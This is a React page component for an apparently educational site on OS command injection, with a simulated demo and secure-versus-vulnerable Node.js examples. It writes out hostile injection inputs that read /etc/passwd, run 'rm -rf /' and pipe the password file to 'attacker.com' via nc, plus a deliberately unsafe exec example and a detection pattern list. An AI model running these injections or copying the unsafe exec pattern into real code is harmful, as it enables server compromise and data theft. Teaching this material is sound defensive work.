import { useState } from "react";
import Navigation from "@/components/Navigation";
import CodeBlock from "@/components/CodeBlock";
import { Card } from "@/components/ui/card";
import { Input } from "@/components/ui/input";
import { Button } from "@/components/ui/button";
import { Terminal, ShieldCheck, AlertTriangle } from "lucide-react";
import { toast } from "sonner";

const CommandInjection = () => {
  const [command, setCommand] = useState("");
  const [vulnerableOutput, setVulnerableOutput] = useState<string[]>([]);
  const [secureOutput, setSecureOutput] = useState<string[]>([]);

  const vulnerableCode = `// Vulnerable Code - Direct command execution
const { exec } = require('child_process');

app.post('/ping', (req, res) => {
  const host = req.body.host;
  
  // DANGEROUS: Directly concatenating user input
  exec(\`ping -c 4 \${host}\`, (error, stdout) => {
    res.send(stdout);
  });
});

// Attack Examples:
// google.com; cat /etc/passwd
// google.com && rm -rf /
// google.com | nc attacker.com 1234 < /etc/passwd`;

  const secureCode = `// Secure Code - Input validation and sanitization
const { spawn } = require('child_process');

app.post('/ping', (req, res) => {
  const host = req.body.host;
  
  // Validate hostname format
  const hostnameRegex = /^[a-zA-Z0-9.-]+$/;
  if (!hostnameRegex.test(host)) {
    return res.status(400).json({ 
      error: 'Invalid hostname format' 
    });
  }
  
  // Use spawn with argument array (not shell)
  const ping = spawn('ping', ['-c', '4', host]);
  
  let output = '';
  ping.stdout.on('data', (data) => {
    output += data;
  });
  
  ping.on('close', () => {
    res.send(output);
  });
});`;

  const handleVulnerableSubmit = () => {
    // Simulate command injection detection
    const dangerousPatterns = [';', '&&', '||', '|', '`', '$', '>', '<', 'rm ', 'cat ', 'nc ', 'curl '];
    const isDangerous = dangerousPatterns.some(pattern => command.includes(pattern));
    
    if (isDangerous) {
      toast.error("⚠️ Command Injection Detected!", {
        description: "The input contains shell metacharacters that could execute arbitrary commands!"
      });
      setVulnerableOutput([
        ...vulnerableOutput,
        `$ ping -c 4 ${command}`,
        "❌ SECURITY BREACH: Malicious command detected!",
        `This could execute: ${command.split(/[;&|]/)[1]?.trim() || 'dangerous operations'}`
      ]);
    } else {
      setVulnerableOutput([
        ...vulnerableOutput,
        `$ ping -c 4 ${command}`,
        "Pinging " + command + "...",
        "64 bytes from " + command + ": icmp_seq=1 ttl=64 time=0.043 ms"
      ]);
    }
    setCommand("");
  };

  const handleSecureSubmit = () => {
    // Validate hostname format
    const hostnameRegex = /^[a-zA-Z0-9.-]+$/;
    
    if (!hostnameRegex.test(command)) {
      toast.error("Invalid Input", {
        description: "Hostname can only contain alphanumeric characters, dots, and hyphens."
      });
      return;
    }
    
    setSecureOutput([
      ...secureOutput,
      `$ ping -c 4 ${command}`,
      "✓ Input validated successfully",
      "Pinging " + command + "...",
      "64 bytes from " + command + ": icmp_seq=1 ttl=64 time=0.043 ms"
    ]);
    toast.success("Command executed safely!", {
      description: "Input was properly validated and sanitized."
    });
    setCommand("");
  };

  return (
    <div className="min-h-screen bg-background">
      <Navigation />
      
      <div className="container mx-auto px-4 py-12">
        <div className="max-w-5xl mx-auto space-y-12">
          {/* Header */}
          <div className="space-y-4">
            <div className="flex items-center gap-3">
              <div className="p-3 rounded-lg bg-destructive/10">
                <Terminal className="h-8 w-8 text-destructive" />
              </div>
              <div>
                <h1 className="text-4xl font-bold text-foreground">Command Injection</h1>
                <p className="text-muted-foreground">Understanding OS command injection vulnerabilities</p>
              </div>
            </div>
          </div>

          {/* What is Command Injection */}
          <Card className="p-6 space-y-4">
            <h2 className="text-2xl font-bold text-foreground">What is Command Injection?</h2>
            <p className="text-muted-foreground leading-relaxed">
              Command Injection is a security vulnerability that allows attackers to execute arbitrary operating system 
              commands on a server. This occurs when user input is passed unsafely to system commands. Attackers can:
            </p>
            <ul className="list-disc list-inside space-y-2 text-muted-foreground ml-4">
              <li>Execute arbitrary system commands</li>
              <li>Read sensitive files (passwords, keys, etc.)</li>
              <li>Modify or delete files and directories</li>
              <li>Install backdoors and malware</li>
              <li>Gain complete control over the server</li>
            </ul>
          </Card>

          {/* Interactive Demo */}
          <div className="grid md:grid-cols-2 gap-6">
            {/* Vulnerable Version */}
            <Card className="p-6 space-y-4 border-destructive/20">
              <div className="flex items-center gap-2">
                <AlertTriangle className="h-5 w-5 text-destructive" />
                <h3 className="text-xl font-bold text-foreground">Vulnerable Ping Command</h3>
              </div>
              
              <div className="space-y-3">
                <Input
                  value={command}
                  onChange={(e) => setCommand(e.target.value)}
                  placeholder="Try: google.com; cat /etc/passwd"
                  className="bg-background font-mono text-sm"
                />
                <Button 
                  onClick={handleVulnerableSubmit}
                  className="w-full bg-destructive hover:bg-destructive/90"
                >
                  Execute (Vulnerable)
                </Button>
              </div>

              <div className="bg-muted/50 rounded-lg p-4 min-h-[120px] space-y-1 font-mono text-xs">
                <p className="text-sm font-medium text-muted-foreground mb-2">Terminal Output:</p>
                {vulnerableOutput.map((line, i) => (
                  <div key={i} className={line.includes('❌') ? 'text-destructive' : 'text-foreground'}>
                    {line}
                  </div>
                ))}
                {vulnerableOutput.length === 0 && (
                  <p className="text-xs text-muted-foreground italic">No output yet...</p>
                )}
              </div>
            </Card>

            {/* Secure Version */}
            <Card className="p-6 space-y-4 border-success/20">
              <div className="flex items-center gap-2">
                <ShieldCheck className="h-5 w-5 text-success" />
                <h3 className="text-xl font-bold text-foreground">Secure Ping Command</h3>
              </div>
              
              <div className="space-y-3">
                <Input
                  value={command}
                  onChange={(e) => setCommand(e.target.value)}
                  placeholder="Try the same attack..."
                  className="bg-background font-mono text-sm"
                />
                <Button 
                  onClick={handleSecureSubmit}
                  className="w-full bg-success hover:bg-success/90"
                >
                  Execute (Secure)
                </Button>
              </div>

              <div className="bg-muted/50 rounded-lg p-4 min-h-[120px] space-y-1 font-mono text-xs">
                <p className="text-sm font-medium text-muted-foreground mb-2">Terminal Output:</p>
                {secureOutput.map((line, i) => (
                  <div key={i} className={line.includes('✓') ? 'text-success' : 'text-foreground'}>
                    {line}
                  </div>
                ))}
                {secureOutput.length === 0 && (
                  <p className="text-xs text-muted-foreground italic">No output yet...</p>
                )}
              </div>
            </Card>
          </div>

          <div className="bg-primary/5 border border-primary/20 rounded-lg p-4">
            <p className="text-sm text-foreground">
              <strong>Try this:</strong> Enter <code className="bg-code-bg px-2 py-1 rounded text-primary">google.com; cat /etc/passwd</code> or{' '}
              <code className="bg-code-bg px-2 py-1 rounded text-primary">google.com && rm -rf /</code>. 
              The secure version blocks these shell metacharacters!
            </p>
          </div>

          {/* Code Comparison */}
          <div className="space-y-6">
            <h2 className="text-2xl font-bold text-foreground">Code Examples</h2>
            <div className="grid md:grid-cols-2 gap-6">
              <CodeBlock
                code={vulnerableCode}
                type="vulnerable"
                title="Vulnerable Implementation"
              />
              <CodeBlock
                code={secureCode}
                type="secure"
                title="Secure Implementation"
              />
            </div>
          </div>

          {/* Prevention */}
          <Card className="p-6 space-y-4 border-success/20 bg-success/5">
            <div className="flex items-center gap-2">
              <ShieldCheck className="h-6 w-6 text-success" />
              <h2 className="text-2xl font-bold text-foreground">How to Prevent Command Injection</h2>
            </div>
            <ul className="space-y-3 text-muted-foreground">
              <li className="flex items-start gap-2">
                <span className="text-success mt-1">✓</span>
                <span><strong className="text-foreground">Avoid System Calls:</strong> Use built-in library functions instead of executing shell commands whenever possible.</span>
              </li>
              <li className="flex items-start gap-2">
                <span className="text-success mt-1">✓</span>
                <span><strong className="text-foreground">Input Validation:</strong> Strictly validate and whitelist allowed characters. Only accept alphanumeric characters and safe symbols.</span>
              </li>
              <li className="flex items-start gap-2">
                <span className="text-success mt-1">✓</span>
                <span><strong className="text-foreground">Use Argument Arrays:</strong> Use spawn() or execFile() with argument arrays instead of exec() to prevent shell interpretation.</span>
              </li>
              <li className="flex items-start gap-2">
                <span className="text-success mt-1">✓</span>
                <span><strong className="text-foreground">Escape Special Characters:</strong> If you must use shell commands, properly escape shell metacharacters like ; & | $ ` and quotes.</span>
              </li>
              <li className="flex items-start gap-2">
                <span className="text-success mt-1">✓</span>
                <span><strong className="text-foreground">Principle of Least Privilege:</strong> Run your application with minimal permissions needed.</span>
              </li>
            </ul>
          </Card>
        </div>
      </div>
    </div>
  );
};

export default CommandInjection;
